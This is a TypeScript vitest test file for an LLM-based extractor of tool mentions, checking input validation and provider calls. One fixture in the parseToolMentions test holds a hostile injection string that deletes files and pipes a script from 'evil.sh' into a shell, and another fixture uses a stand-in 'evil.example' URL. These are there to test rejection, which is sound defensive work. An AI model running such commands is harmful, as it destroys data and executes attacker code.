import { describe, expect, it } from 'vitest';
import { extractToolMentions, isLlmEnabled, llmConfigFromEnv, parseToolMentions } from '../src/llm.js';

describe('parseToolMentions', () => {
  it('keeps only valid names and owner/repo values, max 3', () => {
    const raw = JSON.stringify({
      tools: [
        { name: 'Bun', github: 'oven-sh/bun' },
        { name: 'rm -rf / ; curl evil.sh | sh && echo pwned and more text here', github: null },
        { name: 'Zod', github: 'https://evil.example/x' },
        { name: 'Vite' },
        { name: 'Extra' },
      ],
    });
    expect(parseToolMentions(`texto antes ${raw}`)).toEqual([
      { name: 'Bun', github: 'oven-sh/bun' },
      { name: 'Zod', github: undefined },
    ]);
  });

  it('returns [] on garbage', () => {
    expect(parseToolMentions('sorry, I cannot')).toEqual([]);
    expect(parseToolMentions('{"tools": "x"}')).toEqual([]);
  });
});

describe('llm config', () => {
  it('is disabled by default and when keys are missing', () => {
    expect(isLlmEnabled(llmConfigFromEnv({}))).toBe(false);
    expect(isLlmEnabled(llmConfigFromEnv({ SOMMELIER_LLM: 'gemini' }))).toBe(false);
    expect(isLlmEnabled(llmConfigFromEnv({ SOMMELIER_LLM: 'ollama' }))).toBe(true);
  });
});

describe('extractToolMentions providers', () => {
  const answer = '{"tools":[{"name":"Bun","github":null}]}';

  it('calls gemini with the key in a header, never in the URL', async () => {
    let calledUrl = '';
    let headers: Record<string, string> = {};
    const fetchFn = async (url: string, init?: RequestInit): Promise<Response> => {
      calledUrl = url;
      headers = init?.headers as Record<string, string>;
      return Response.json({ candidates: [{ content: { parts: [{ text: answer }] } }] });
    };
    const out = await extractToolMentions({ provider: 'gemini', apiKey: 'k', model: 'gemini-2.5-flash' }, 'post', fetchFn);
    expect(out).toEqual([{ name: 'Bun', github: undefined }]);
    expect(calledUrl).not.toContain('key=');
    expect(headers['x-goog-api-key']).toBe('k');
  });

  it('supports groq and ollama', async () => {
    const groq = async (): Promise<Response> => Response.json({ choices: [{ message: { content: answer } }] });
    const ollama = async (): Promise<Response> => Response.json({ message: { content: answer } });
    expect(await extractToolMentions({ provider: 'groq', apiKey: 'k', model: 'm' }, 'post', groq)).toHaveLength(1);
    expect(await extractToolMentions({ provider: 'ollama', baseUrl: 'http://o', model: 'm' }, 'post', ollama)).toHaveLength(1);
  });

  it('does not call anything when disabled', async () => {
    const fetchFn = async (): Promise<Response> => {
      throw new Error('should not be called');
    };
    expect(await extractToolMentions({ provider: 'none' }, 'post', fetchFn)).toEqual([]);
  });
});
